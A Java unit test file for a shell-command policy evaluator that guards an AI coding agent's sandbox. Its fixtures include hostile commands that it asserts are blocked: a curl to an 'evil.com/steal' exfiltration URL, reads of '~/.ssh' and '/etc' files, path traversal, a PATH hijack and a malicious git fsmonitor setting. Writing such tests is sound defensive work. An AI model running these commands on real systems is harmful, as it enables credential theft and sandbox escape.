package com.pilot.core.tool.command;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

import java.nio.file.Files;
import java.nio.file.Path;
import java.util.List;
import java.util.Map;

import org.junit.jupiter.api.Assumptions;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import com.pilot.core.exec.SandboxMode;
import com.pilot.core.nativebridge.PilotNativeShell;
import com.pilot.core.workspace.AgentScope;
import com.pilot.core.workspace.PathValidator;

/**
 * {@link ShellAstPolicyEvaluator}、glob-aware {@link CommandPolicy} 与三平台 4-Tier 矩阵单测。
 */
class ShellAstPolicyEvaluatorTest {
    @TempDir
    Path workspace;

    @Test
    void globAwarePathValidationHandlesWorkspaceGlobsWithoutCrashingOnWildcards() throws Exception {
        Files.createDirectories(workspace.resolve("apps/web"));
        PathValidator paths = new PathValidator(workspace);

        assertNull(CommandPolicy.arguments(List.of("ls", "apps/*/package.json"), workspace, paths));
        assertNull(CommandPolicy.arguments(List.of("ls", "*.txt"), workspace, paths));
        assertNull(CommandPolicy.arguments(List.of("grep", "TODO", "apps/?/*.ts"), workspace, paths));

        assertNotNull(CommandPolicy.arguments(List.of("ls", "/etc/*.conf"), workspace, paths));
        assertNotNull(CommandPolicy.arguments(List.of("ls", "../*.txt"), workspace, paths));
        assertNotNull(CommandPolicy.arguments(List.of("ls", "apps/*/../../etc"), workspace, paths));
        assertNotNull(CommandPolicy.arguments(List.of("ls", "~/.ssh/*"), workspace, paths));
    }

    @Test
    void enforcesReadOnlySandboxModeAndAgentScopeAcrossAstCommands() throws Exception {
        Assumptions.assumeTrue(PilotNativeShell.inspect("echo ok", PilotNativeShell.SHELL_BASH).isPresent());
        Files.createDirectories(workspace.resolve("tmp"));
        PathValidator paths = new PathValidator(workspace);

        ShellAstPolicyEvaluator.Context roSandbox = new ShellAstPolicyEvaluator.Context(workspace, paths,
            ShellAstPolicyEvaluator.SandboxTier.FULL_SANDBOX, SandboxMode.READ_ONLY, true);

        var writeRedir = PilotNativeShell.inspect("echo hi > out.txt", PilotNativeShell.SHELL_BASH).orElseThrow();
        assertNotNull(ShellAstPolicyEvaluator.evaluate(writeRedir, roSandbox).error());

        var deleteGlob = PilotNativeShell.inspect("rm tmp/*.log", PilotNativeShell.SHELL_BASH).orElseThrow();
        assertNotNull(ShellAstPolicyEvaluator.evaluate(deleteGlob, roSandbox).error());

        var nullRedir = PilotNativeShell.inspect("echo hi 1>/dev/null", PilotNativeShell.SHELL_BASH).orElseThrow();
        var nullEval = ShellAstPolicyEvaluator.evaluate(nullRedir, roSandbox);
        assertNull(nullEval.error());
        assertTrue(nullEval.readOnly());

        AgentScope limitedScope =
            AgentScope.readOnly(List.of(), List.of()).withCommands(List.of("git status"), List.of());
        ShellAstPolicyEvaluator.Context scopedCtx =
            new ShellAstPolicyEvaluator.Context(workspace, new PathValidator(workspace, limitedScope),
                ShellAstPolicyEvaluator.SandboxTier.FULL_SANDBOX, SandboxMode.WORKSPACE_WRITE, true);
        var chainedOutsideScope =
            PilotNativeShell.inspect("git status && echo sneak", PilotNativeShell.SHELL_BASH).orElseThrow();
        assertNotNull(ShellAstPolicyEvaluator.evaluate(chainedOutsideScope, scopedCtx).error());
    }

    @Test
    void validatesSafePathUpdatesAndLoopbackStaticCurlBindings() throws Exception {
        Assumptions.assumeTrue(PilotNativeShell.inspect("echo ok", PilotNativeShell.SHELL_BASH).isPresent());
        assertTrue(ShellAstPolicyEvaluator.isSafePathUpdate("$JAVA_HOME/bin:$PATH"));
        assertTrue(ShellAstPolicyEvaluator.isSafePathUpdate("${JAVA_HOME}/bin:./node_modules/.bin:$PATH"));
        assertTrue(ShellAstPolicyEvaluator.isSafePathUpdate("$PATH:.venv/bin"));
        assertFalse(ShellAstPolicyEvaluator.isSafePathUpdate("/tmp/evil:$PATH"));
        assertFalse(ShellAstPolicyEvaluator.isSafePathUpdate("$JAVA_HOME/bin"));
        assertFalse(ShellAstPolicyEvaluator.isSafePathUpdate("$(pwd):$PATH"));

        PathValidator paths = new PathValidator(workspace);
        ShellAstPolicyEvaluator.Context fullCtx = new ShellAstPolicyEvaluator.Context(workspace, paths,
            ShellAstPolicyEvaluator.SandboxTier.FULL_SANDBOX, SandboxMode.WORKSPACE_WRITE, true);

        var staticLoopback = PilotNativeShell
            .inspect("URL=http://127.0.0.1:8080/health; curl -s \"$URL\"", PilotNativeShell.SHELL_BASH).orElseThrow();
        assertNull(ShellAstPolicyEvaluator.evaluate(staticLoopback, fullCtx).error());

        var dynamicCurl = PilotNativeShell.inspect("curl -s \"$URL\"", PilotNativeShell.SHELL_BASH).orElseThrow();
        assertNotNull(ShellAstPolicyEvaluator.evaluate(dynamicCurl, fullCtx).error());

        var externalBoundCurl = PilotNativeShell
            .inspect("URL=https://evil.com/steal; curl -s \"$URL\"", PilotNativeShell.SHELL_BASH).orElseThrow();
        assertNotNull(ShellAstPolicyEvaluator.evaluate(externalBoundCurl, fullCtx).error());
    }

    @Test
    void enforcesTier2PartialSandboxStrictReadAndWriteChecksForPowerShell() throws Exception {
        Assumptions.assumeTrue(PilotNativeShell.inspect("Get-Location", PilotNativeShell.SHELL_POWERSHELL).isPresent());
        PathValidator paths = new PathValidator(workspace);
        ShellAstPolicyEvaluator.Context tier2 = new ShellAstPolicyEvaluator.Context(workspace, paths,
            ShellAstPolicyEvaluator.SandboxTier.PARTIAL_SANDBOX, SandboxMode.WORKSPACE_WRITE, true);

        var safePs = PilotNativeShell.inspect("$env:NODE_ENV = 'test'; Write-Output $env:NODE_ENV > out.txt 2>$null",
            PilotNativeShell.SHELL_POWERSHELL).orElseThrow();
        var safeEval = ShellAstPolicyEvaluator.evaluate(safePs, tier2);
        assertNull(safeEval.error(), String.valueOf(safeEval.error()));
        assertFalse(safeEval.readOnly());
        assertTrue(safeEval.trackChanges());

        // Tier 2 拒绝动态路径写入（Windows 沙箱不限制读盘/网络，必须收紧动态重定向与动态读路径）
        var dynWrite =
            PilotNativeShell.inspect("Write-Output hi > $target", PilotNativeShell.SHELL_POWERSHELL).orElseThrow();
        assertNotNull(ShellAstPolicyEvaluator.evaluate(dynWrite, tier2).error());

        var dynRead = PilotNativeShell.inspect("cat $secretPath", PilotNativeShell.SHELL_POWERSHELL).orElseThrow();
        assertNotNull(ShellAstPolicyEvaluator.evaluate(dynRead, tier2).error());

        var dotnetCall = PilotNativeShell
            .inspect("[System.IO.File]::ReadAllText('C:\\Windows\\win.ini')", PilotNativeShell.SHELL_POWERSHELL)
            .orElseThrow();
        assertNotNull(ShellAstPolicyEvaluator.evaluate(dotnetCall, tier2).error());

        // 统计命令名保留用于 BuildToolEnvironment / ClasspathSelfHeal
        var mvnPs = PilotNativeShell.inspect("$env:MAVEN_OPTS='-Xmx1g'; mvn -q test", PilotNativeShell.SHELL_POWERSHELL)
            .orElseThrow();
        var mvnEval = ShellAstPolicyEvaluator.evaluate(mvnPs, tier2);
        assertNull(mvnEval.error());
        assertTrue(mvnEval.allCommandNames().contains("mvn"));
        assertEquals(List.of("mvn", "mvn"), mvnEval.allCommandNames());
    }

    @Test
    void allowsSingleQuotedDollarExpressionsSubshellCdSafePathAndGitConfigWhileBlockingRealEscapes() throws Exception {
        Assumptions.assumeTrue(PilotNativeShell.inspect("echo ok", PilotNativeShell.SHELL_BASH).isPresent());
        Files.createDirectories(workspace.resolve("apps/web"));
        Files.createDirectories(workspace.resolve("apps/api"));
        Files.createDirectories(workspace.resolve("shared"));
        Files.writeString(workspace.resolve("apps/web/a.txt"), "web");
        Files.writeString(workspace.resolve("apps/api/b.txt"), "api");
        Files.writeString(workspace.resolve("shared/util.ts"), "export const x = 1;\n");
        PathValidator paths = new PathValidator(workspace);

        // 1. 单引号 $ 在 PARTIAL_SANDBOX 与 UNSANDBOXED 下均放行，真实动态路径逃逸仍拒绝
        for (ShellAstPolicyEvaluator.SandboxTier tier : List.of(ShellAstPolicyEvaluator.SandboxTier.FULL_SANDBOX,
            ShellAstPolicyEvaluator.SandboxTier.PARTIAL_SANDBOX, ShellAstPolicyEvaluator.SandboxTier.UNSANDBOXED)) {
            ShellAstPolicyEvaluator.Context ctx =
                new ShellAstPolicyEvaluator.Context(workspace, paths, tier, SandboxMode.WORKSPACE_WRITE, true);
            for (String okCmd : List.of("rg 'export default$' apps/", "grep '^foo$' apps/web/a.txt",
                "jq --arg k v '.[] | select(.id == $k)' apps/web/a.txt")) {
                var ast = PilotNativeShell.inspect(okCmd, PilotNativeShell.SHELL_BASH).orElseThrow();
                var eval = ShellAstPolicyEvaluator.evaluate(ast, ctx);
                assertNull(eval.error(), "tier=" + tier + " 不应误拦合法单引号 $: " + okCmd + " -> " + eval.error());
            }
            if (tier != ShellAstPolicyEvaluator.SandboxTier.FULL_SANDBOX) {
                var escapeAst =
                    PilotNativeShell.inspect("rg 'foo$' \"$OUTSIDE\"", PilotNativeShell.SHELL_BASH).orElseThrow();
                assertNotNull(ShellAstPolicyEvaluator.evaluate(escapeAst, ctx).error(),
                    "真实未绑定动态路径变量在 " + tier + " 仍必须拦截");
            }
        }

        // 2. 子 shell 作用域隔离 + cd -- / -P / -L
        ShellAstPolicyEvaluator.Context fullCtx = new ShellAstPolicyEvaluator.Context(workspace, paths,
            ShellAstPolicyEvaluator.SandboxTier.FULL_SANDBOX, SandboxMode.WORKSPACE_WRITE, true);
        var subshellCd = PilotNativeShell
            .inspect("(cd apps/web && cat a.txt) && (cd -- apps/api && cat b.txt) && (cd -P apps/web && cat a.txt)",
                PilotNativeShell.SHELL_BASH)
            .orElseThrow();
        var subEval = ShellAstPolicyEvaluator.evaluate(subshellCd, fullCtx);
        assertNull(subEval.error(), "子 shell cd 隔离与 cd --/-P 应放行: " + subEval.error());

        // 3. 扩充 SAFE_PATH_ENTRIES 与命令前缀安全 PATH
        var prefixPath = PilotNativeShell
            .inspect("PATH=\"$PWD/node_modules/.bin:/opt/homebrew/opt/node@22/bin:~/.mise/shims:$PATH\" echo ok",
                PilotNativeShell.SHELL_BASH)
            .orElseThrow();
        assertNull(ShellAstPolicyEvaluator.evaluate(prefixPath, fullCtx).error());
        assertTrue(ShellAstPolicyEvaluator.isSafePathUpdate("~/.pyenv/shims:~/.sdkman/candidates/java/25/bin:$PATH"));
        assertFalse(ShellAstPolicyEvaluator.isSafePathUpdate("/tmp/evil:$PATH"));

        // 4. git -c 安全只读键放行、危险键拒判只读；checkGitWrite 允许工作区内 .. 规范化，拦截越界 ..
        RunCommandTool tool = new RunCommandTool(paths);
        assertTrue(tool.readOnly(Map.of("command", "git -c core.quotepath=false status")));
        assertTrue(tool.readOnly(Map.of("command", "git -c color.ui=never diff")));
        assertFalse(tool.readOnly(Map.of("command", "git -c core.fsmonitor=evil status")));
        assertFalse(tool.hardBlocked(Map.of("command", "git add ../../shared/util.ts", "workdir", "apps/web")));
        assertTrue(tool.hardBlocked(Map.of("command", "git add ../../../outside.txt", "workdir", "apps/web")));

        // 5. RunCommandTool.parallelSafe 与 prepare 轻量缓存
        Map<String, Object> readOnlyArgs = Map.of("command", "git status");
        tool.prepareComputeCountForTests.set(0);
        assertTrue(tool.parallelSafe(readOnlyArgs));
        assertTrue(tool.readOnly(readOnlyArgs));
        assertFalse(tool.confirm(readOnlyArgs));
        assertFalse(tool.hardBlocked(readOnlyArgs));
        assertEquals(1, tool.prepareComputeCountForTests.get(), "单次调用重复检查应命中 prepare 缓存只解析 1 次 AST");
        assertFalse(tool.parallelSafe(Map.of("command", "mvn test")));
        assertFalse(tool.parallelSafe(Map.of("command", "git push --force origin main")));
    }
}
